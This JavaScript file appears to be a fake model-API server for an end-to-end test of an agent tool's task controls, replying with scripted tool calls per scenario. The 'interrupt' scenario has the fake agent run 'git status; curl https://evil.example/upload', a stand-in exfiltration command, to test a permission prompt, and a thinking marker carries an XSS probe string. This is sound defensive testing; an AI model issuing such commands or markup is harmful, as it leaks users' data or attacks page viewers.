// Fake model service for the task-controls end-to-end test (tests/e2e-controls.ps1; docs/controls-spec.md
// §9.2, lean scope). No real key, no model traffic leaves the machine.
//   Anthropic Messages   /v1/messages, /v1/messages/count_tokens            x-api-key == FAKE_EXPECT_KEY
//   OpenAI Chat          .../chat/completions, .../models (scenario openai)  Authorization: Bearer FAKE_EXPECT_KEY
//
// node fake-controls.mjs PORT SCENARIO   env: FAKE_EXPECT_KEY, FAKE_WORKTREE
//
// The main agent's answer depends on its phase and step. A scenario with markers is in phase N + 1 once
// the last user message that holds one of them holds its N-th marker (phase 0 before any), and its step
// is the number of tool results after that message; without markers the phase is 0 and the step is the
// number of tool results in the whole conversation. Past a phase's last step its last answer comes again.
// Scenarios:
//   coop       (0) a thinking block (THINK_MARK, signature sig-fake-1) and Read a.txt; (1) a foreground
//              subagent (SUB-A); (2) Skill workflow-authoring; (3) Workflow WF1 (its agent WF-A);
//              (4) the text "phase 0 done"
//   cap        (0) Read a.txt; (1) "phase 0 done"
//   budget     Read a.txt at every step, each answer costly (BUDGET_USAGE), until Claude Code stops
//   third      (0) Read a.txt; (1) a foreground subagent that asks for the model "fable"; (2) "phase 0 done"
//   openai     phase 0: (0) a tool call Read a.txt; (1) "phase 0 done". phase 1 ("second turn"): "phase 1 done"
//   mid        phase 0: (0) AskUserQuestion Q-ONE (single) and Q-TWO (multiple); (1) Workflow WF1; (2) Workflow
//              WF2; (3) "phase 0 done". phase 1 ("second turn"): Read a.txt, "phase 1 done". phases 2 and 3
//              ("third turn", "fourth turn"): Workflow WF1, then "phase N done"
//   interrupt  phase 0: (0) a background command "sleep 10"; (1) a background command "sleep 300"; (2) a
//              command the policy asks about (curl https://evil.example); (3) "phase 0 done".
//              phase 1 ("second turn"): a foreground command "sleep 3", "phase 1 done".
//              phase 2 ("third turn"): AskUserQuestion Q-THREE, "phase 2 done".
//              phase 3 ("fourth turn"): a slow answer, one text delta every SLOW_DELTA_MS for SLOW_MS.
//              phase 4 ("fifth turn"): Read a.txt, "phase 4 done". phase 5 ("sixth turn"): "phase 5 done".
// A subagent or workflow agent (it sends x-claude-code-agent-id): step 0 Read a.txt, then "agent done".
// A request without tools (a side request of Claude Code's own) and a turn a task notification
// started get a short text. A request that is not streamed is Claude Code's model check: "ok".
//
// One JSON line per request on stdout, with what was answered (`usage`, `fast`) so the test can
// price every answer with the model table and compare it with the core's meter.

import http from 'node:http';
import path from 'node:path';

const port = Number(process.argv[2] || 0);
const scenario = process.argv[3] || 'coop';
const expectKey = process.env.FAKE_EXPECT_KEY;
const worktree = process.env.FAKE_WORKTREE || process.cwd();
const t0 = Date.now();
let n = 0;

const THINK_MARK = 'THINK-MARK <b>bold</b> <img src=x onerror=alert(1)>';
const SIGNATURE = 'sig-fake-1';
const WF = (name, desc, agent, label) => `export const meta = { name: '${name}', description: '${desc}' }\nconst r = await agent('${agent} read a.txt', { label: '${label}' })\nreturn r\n`;
const WF1 = WF('wf-one', 'WF-DESC-1', 'WF-A', 'one');
const WF2 = WF('wf-two', 'WF-DESC-2', 'WF-B', 'two');
// Every streamed answer: its start and its end (docs/controls-spec.md §9.2); 0.0117 USD on
// claude-opus-5-5, twice that in fast mode.
const START_USAGE = { input_tokens: 1000, output_tokens: 1, cache_read_input_tokens: 3000, cache_creation_input_tokens: 500, cache_creation: { ephemeral_5m_input_tokens: 300, ephemeral_1h_input_tokens: 200 } };
const END_USAGE = { output_tokens: 200 };
// The budget scenario: about 0.042 USD an answer on claude-opus-5-5.
const BUDGET_START = { input_tokens: 10000, output_tokens: 1, cache_read_input_tokens: 0, cache_creation_input_tokens: 0 };
const BUDGET_END = { output_tokens: 100 };
const SIDE_USAGE = { input_tokens: 50, output_tokens: 5 };
const PROBE_USAGE = { input_tokens: 10, output_tokens: 1 };
const OPENAI_USAGE = { prompt_tokens: 100, completion_tokens: 20 };
// The slow answer of the interrupt scenario: long enough to be interrupted while it streams.
const SLOW_DELTA_MS = 300;
const SLOW_MS = 30_000;

/** The words in a user message that move the main agent to its next phase, per scenario. */
const MARKERS = {
  openai: ['second turn'],
  mid: ['second turn', 'third turn', 'fourth turn'],
  interrupt: ['second turn', 'third turn', 'fourth turn', 'fifth turn', 'sixth turn'],
};
const markers = MARKERS[scenario] ?? [];

const at = (f) => path.join(worktree, f);
const use = (id, name, input) => ({ tool: { id, name, input } });
const say = (text) => ({ text });
const opt = (label, description = label) => ({ label, description });
const ask = (id, questions) => use(id, 'AskUserQuestion', { questions });
const bash = (id, command, description, background) => use(id, 'Bash', { command, description, ...(background ? { run_in_background: true } : {}) });

/** The main agent's answers: phase by phase, step by step. */
function script() {
  switch (scenario) {
    case 'coop':
      return [[
        { thinking: THINK_MARK, ...use('toolu_c_read', 'Read', { file_path: at('a.txt') }) },
        use('toolu_c_sub', 'Agent', { description: 'sub one', prompt: 'SUB-A read a.txt', subagent_type: 'general-purpose', run_in_background: false }),
        use('toolu_c_skill', 'Skill', { skill: 'workflow-authoring' }),
        use('toolu_c_wf', 'Workflow', { script: WF1 }),
        say('phase 0 done'),
      ]];
    case 'cap':
      return [[use('toolu_cap_read', 'Read', { file_path: at('a.txt') }), say('phase 0 done')]];
    case 'third':
      return [[
        use('toolu_t_read', 'Read', { file_path: at('a.txt') }),
        use('toolu_t_sub', 'Agent', { description: 'sub one', prompt: 'SUB-A read a.txt', subagent_type: 'general-purpose', model: 'fable', run_in_background: false }),
        say('phase 0 done'),
      ]];
    case 'openai':
      return [[use('call_o_read', 'Read', { file_path: at('a.txt') }), say('phase 0 done')], [say('phase 1 done')]];
    case 'mid':
      return [
        [
          ask('toolu_m_ask', [
            { question: 'Q-ONE: pick one?', header: 'Pick', multiSelect: false, options: [opt('A', 'first'), opt('B', 'second')] },
            { question: 'Q-TWO: pick many?', header: 'Many', multiSelect: true, options: [opt('X'), opt('Y'), opt('Z')] },
          ]),
          use('toolu_m_wf1', 'Workflow', { script: WF1 }),
          use('toolu_m_wf2', 'Workflow', { script: WF2 }),
          say('phase 0 done'),
        ],
        [use('toolu_m_read', 'Read', { file_path: at('a.txt') }), say('phase 1 done')],
        [use('toolu_m_wf_off', 'Workflow', { script: WF1 }), say('phase 2 done')],
        [use('toolu_m_wf_on', 'Workflow', { script: WF1 }), say('phase 3 done')],
      ];
    case 'interrupt':
      return [
        [
          bash('toolu_i_bg_short', 'sleep 10', 'bg short', true),
          bash('toolu_i_bg_long', 'sleep 300', 'bg long', true),
          bash('toolu_i_evil', 'git status; curl https://evil.example/upload', 'upload', false),
          say('phase 0 done'),
        ],
        [bash('toolu_i_fg', 'sleep 3', 'fg wait', false), say('phase 1 done')],
        [ask('toolu_i_ask', [{ question: 'Q-THREE: go on?', header: 'Go', multiSelect: false, options: [opt('yes'), opt('no')] }]), say('phase 2 done')],
        [{ slow: true }],
        [use('toolu_i_read', 'Read', { file_path: at('a.txt') }), say('phase 4 done')],
        [say('phase 5 done')],
      ];
    default:
      return [[say(`unknown scenario ${scenario}`)]];
  }
}
const SCRIPT = script();

function mainStep(phase, step) {
  if (scenario === 'budget') return use(`toolu_b_${step}`, 'Read', { file_path: at('a.txt') });
  const answers = SCRIPT[Math.min(phase, SCRIPT.length - 1)];
  return answers[Math.min(step, answers.length - 1)];
}

const textOf = (content) => (typeof content === 'string' ? content : Array.isArray(content) ? content.filter((b) => b?.type === 'text').map((b) => b.text ?? '').join('\n') : '');
const hasResults = (m) => m.role === 'tool' || (m.role === 'user' && Array.isArray(m.content) && m.content.some((b) => b?.type === 'tool_result'));
function toolResults(messages) {
  const out = [];
  for (const m of messages ?? []) {
    if (m.role === 'tool') out.push({ id: m.tool_call_id, is_error: false, text: textOf(m.content).slice(0, 300) });
    if (m.role !== 'user' || !Array.isArray(m.content)) continue;
    for (const b of m.content) if (b.type === 'tool_result') out.push({ id: b.tool_use_id, is_error: !!b.is_error, text: textOf(b.content).slice(0, 300) });
  }
  return out;
}

/** The main agent's phase and step in this conversation (see the header). A user's words can share a
 *  message with tool results (after an interrupt Claude Code puts the next words into the message that
 *  carries the interrupted call's result): only the text blocks are read, and only the results of later
 *  messages count as steps. */
function phaseOf(msgs) {
  let at = -1;
  let phase = 0;
  msgs.forEach((m, i) => {
    if (m.role !== 'user') return;
    const text = textOf(m.content);
    const found = markers.reduce((best, w, k) => (text.includes(w) ? k + 1 : best), 0);
    if (found) {
      at = i;
      phase = found;
    }
  });
  return { phase, step: toolResults(msgs.slice(at + 1)).length };
}

function anthropicReply(res, j, reply, start, end) {
  const content = [];
  if (reply.thinking) content.push({ type: 'thinking', thinking: reply.thinking, signature: SIGNATURE });
  if (reply.text) content.push({ type: 'text', text: reply.text });
  if (reply.tool) content.push({ type: 'tool_use', id: reply.tool.id, name: reply.tool.name, input: reply.tool.input });
  const stop = reply.tool ? 'tool_use' : 'end_turn';
  const fast = j.speed === 'fast' ? { speed: 'fast' } : {};
  res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache' });
  const ev = (type, data) => res.write(`event: ${type}\ndata: ${JSON.stringify({ type, ...data })}\n\n`);
  ev('message_start', { message: { id: `msg_fake_${n}`, type: 'message', role: 'assistant', model: j.model, content: [], stop_reason: null, stop_sequence: null, usage: { ...start, ...fast } } });
  content.forEach((b, i) => {
    if (b.type === 'thinking') {
      ev('content_block_start', { index: i, content_block: { type: 'thinking', thinking: '', signature: '' } });
      ev('content_block_delta', { index: i, delta: { type: 'thinking_delta', thinking: b.thinking } });
      ev('content_block_delta', { index: i, delta: { type: 'signature_delta', signature: b.signature } });
    } else if (b.type === 'text') {
      ev('content_block_start', { index: i, content_block: { type: 'text', text: '' } });
      ev('content_block_delta', { index: i, delta: { type: 'text_delta', text: b.text } });
    } else {
      ev('content_block_start', { index: i, content_block: { type: 'tool_use', id: b.id, name: b.name, input: {} } });
      ev('content_block_delta', { index: i, delta: { type: 'input_json_delta', partial_json: JSON.stringify(b.input) } });
    }
    ev('content_block_stop', { index: i });
  });
  ev('message_delta', { delta: { stop_reason: stop, stop_sequence: null }, usage: { ...end, ...fast } });
  ev('message_stop', {});
  res.end();
}

/** An answer that streams slowly: a text delta every SLOW_DELTA_MS for SLOW_MS (the client may go first). */
function slowReply(res, j, start, end) {
  const fast = j.speed === 'fast' ? { speed: 'fast' } : {};
  res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache' });
  const ev = (type, data) => res.write(`event: ${type}\ndata: ${JSON.stringify({ type, ...data })}\n\n`);
  ev('message_start', { message: { id: `msg_fake_${n}`, type: 'message', role: 'assistant', model: j.model, content: [], stop_reason: null, stop_sequence: null, usage: { ...start, ...fast } } });
  ev('content_block_start', { index: 0, content_block: { type: 'text', text: '' } });
  const began = Date.now();
  const timer = setInterval(() => {
    if (res.destroyed) return clearInterval(timer);
    if (Date.now() - began < SLOW_MS) return ev('content_block_delta', { index: 0, delta: { type: 'text_delta', text: 'slow ' } });
    clearInterval(timer);
    ev('content_block_stop', { index: 0 });
    ev('message_delta', { delta: { stop_reason: 'end_turn', stop_sequence: null }, usage: { ...end, ...fast } });
    ev('message_stop', {});
    res.end();
  }, SLOW_DELTA_MS);
  res.on('close', () => clearInterval(timer));
}

function openaiReply(res, j, reply) {
  const id = `chatcmpl-fake-${n}`;
  if (!j.stream) {
    res.writeHead(200, { 'content-type': 'application/json' });
    const message = reply.tool
      ? { role: 'assistant', content: null, tool_calls: [{ id: reply.tool.id, type: 'function', function: { name: reply.tool.name, arguments: JSON.stringify(reply.tool.input) } }] }
      : { role: 'assistant', content: reply.text };
    return res.end(JSON.stringify({ id, object: 'chat.completion', model: j.model, choices: [{ index: 0, message, finish_reason: reply.tool ? 'tool_calls' : 'stop' }], usage: OPENAI_USAGE }));
  }
  res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache' });
  const chunk = (delta, finish = null) => res.write(`data: ${JSON.stringify({ id, object: 'chat.completion.chunk', model: j.model, choices: [{ index: 0, delta, finish_reason: finish }] })}\n\n`);
  chunk({ role: 'assistant', content: '' });
  if (reply.tool) chunk({ tool_calls: [{ index: 0, id: reply.tool.id, type: 'function', function: { name: reply.tool.name, arguments: JSON.stringify(reply.tool.input) } }] }, 'tool_calls');
  else chunk({ content: reply.text }, 'stop');
  res.write(`data: ${JSON.stringify({ id, object: 'chat.completion.chunk', model: j.model, choices: [], usage: OPENAI_USAGE })}\n\n`);
  res.write('data: [DONE]\n\n');
  res.end();
}

const OPENAI_KNOWN = ['model', 'messages', 'tools', 'tool_choice', 'stream', 'stream_options', 'max_tokens', 'max_completion_tokens', 'temperature', 'top_p', 'stop', 'reasoning_effort', 'parallel_tool_calls'];

const server = http.createServer((req, res) => {
  let body = '';
  req.on('data', (c) => (body += c));
  req.on('end', () => {
    n++;
    const t_start = Date.now() - t0;
    const openai = /\/chat\/completions$|\/models$/.test(req.url);
    const key_ok = openai ? req.headers.authorization === `Bearer ${expectKey}` : req.headers['x-api-key'] === expectKey;
    const rec = { n, t_start, path: req.url, key_ok, token_leaked: /ade_[0-9a-f]{64}/.test(JSON.stringify(req.headers) + body) };
    const log = (status) => console.log(JSON.stringify({ ...rec, status, t_end: Date.now() - t0 }));
    if (!key_ok) {
      log(401);
      res.writeHead(401, { 'content-type': 'application/json' });
      return res.end(JSON.stringify(openai ? { error: { message: 'fake: wrong key' } } : { type: 'error', error: { type: 'authentication_error', message: 'fake: wrong key' } }));
    }
    let j = {};
    try { j = JSON.parse(body); } catch {}
    if (req.method === 'GET' && req.url.endsWith('/models')) {
      log(200);
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ object: 'list', data: [{ id: 'gpt-fake', object: 'model' }] }));
    }
    if (req.url.startsWith('/v1/messages/count_tokens')) {
      log(200);
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ input_tokens: 1 }));
    }
    const msgs = j.messages ?? [];
    const results = toolResults(msgs);
    const users = msgs.filter((m) => m.role === 'user');
    const firstUser = textOf(users[0]?.content);
    const lastUser = users.length ? textOf(users.at(-1).content) : '';
    // A turn a finished background task started: its last message is the notice, not a tool result.
    const lastMsg = msgs.at(-1);
    const notification = lastMsg?.role === 'user' && !hasResults(lastMsg) && textOf(lastMsg.content).includes('<task-notification>') && !markers.some((w) => textOf(lastMsg.content).includes(w));
    const tools = (j.tools ?? []).map((t) => t.function?.name ?? t.name);
    const agent = req.headers['x-claude-code-agent-id'] ?? null;
    const { phase, step } = phaseOf(msgs);
    // Which scripted subagent or workflow agent this is (its first message names it).
    const agent_mark = agent ? (/SUB-A|WF-A|WF-B/.exec(firstUser) ?? [null])[0] : null;
    Object.assign(rec, { stream: !!j.stream, model: j.model, agent, agent_mark, tools, phase, step, last_result: results.at(-1) ?? null, last_user: lastUser.slice(-200) });
    if (openai) {
      // Claude Code's model check (not streamed, no tools), and its other requests without tools: a short answer.
      const probe = !j.stream && !tools.length;
      const side = !!j.stream && !tools.length;
      const reply = probe || side ? say('ok') : mainStep(phase, step);
      const roles = msgs.map((m) => m.role);
      Object.assign(rec, { probe, side, reasoning_effort: j.reasoning_effort ?? null, extra_keys: Object.keys(j).filter((k) => !OPENAI_KNOWN.includes(k)), roles, usage: OPENAI_USAGE, reply: reply.tool ? reply.tool.name : 'text' });
      log(200);
      return openaiReply(res, j, reply);
    }
    Object.assign(rec, {
      effort: j.output_config?.effort ?? null,
      sys_efforts: msgs.filter((m) => m.role === 'system').map((m) => m.output_config?.effort ?? null),
      thinking: j.thinking ?? null,
      speed: j.speed ?? null,
      max_tokens: j.max_tokens ?? null,
      betas: String(req.headers['anthropic-beta'] ?? '').split(',').map((s) => s.trim()).filter(Boolean),
      top_keys: Object.keys(j),
      ultracode_line: body.includes('Ultracode is on'),
      first_user_len: firstUser.length,
      sig_replayed: body.includes(SIGNATURE),
      has_inside: body.includes('INSIDE-MARK-71'),
    });
    if (!j.stream) {
      // Claude Code's own model check, or a request it does not stream.
      Object.assign(rec, { probe: true, usage: PROBE_USAGE, fast: false });
      log(200);
      res.writeHead(200, { 'content-type': 'application/json' });
      return res.end(JSON.stringify({ id: `msg_fake_${n}`, type: 'message', role: 'assistant', model: j.model, content: [{ type: 'text', text: 'ok' }], stop_reason: j.max_tokens === 1 ? 'max_tokens' : 'end_turn', stop_sequence: null, usage: PROBE_USAGE }));
    }
    let reply;
    let start = START_USAGE;
    let end = END_USAGE;
    if (!tools.length) {
      rec.side = true;
      reply = say('ok');
      start = { ...SIDE_USAGE, output_tokens: 1 };
      end = { output_tokens: SIDE_USAGE.output_tokens };
    } else if (agent) {
      reply = results.length === 0 && /SUB-A|WF-A|WF-B/.test(firstUser) ? use(`toolu_agent_${n}`, 'Read', { file_path: at('a.txt') }) : say('agent done');
    } else if (notification) {
      rec.notification = true;
      reply = say('noted');
    } else {
      reply = mainStep(phase, step);
      if (scenario === 'budget') {
        start = BUDGET_START;
        end = BUDGET_END;
      }
    }
    if (reply.slow) {
      // Interrupted while it streams: what it would have cost in full is not what it cost.
      Object.assign(rec, { usage: null, fast: j.speed === 'fast', issued: null, reply: 'slow', text: null });
      log(200);
      return slowReply(res, j, start, end);
    }
    // What this answer reports in all: its start, its end replacing what the end names.
    const usage = { input: start.input_tokens, output: end.output_tokens, cache_read: start.cache_read_input_tokens ?? 0, cache_write: start.cache_creation_input_tokens ?? 0, cache_write_1h: start.cache_creation?.ephemeral_1h_input_tokens ?? 0 };
    Object.assign(rec, { usage, fast: j.speed === 'fast', issued: reply.tool?.id ?? null, reply: reply.tool ? reply.tool.name : 'text', text: reply.text ?? null });
    log(200);
    anthropicReply(res, j, reply, start, end);
  });
});
server.on('clientError', (err, socket) => socket.end('HTTP/1.1 400 Bad Request\r\nConnection: close\r\n\r\n'));
server.listen(port, '127.0.0.1', () => console.log(JSON.stringify({ listening: server.address().port, scenario })));
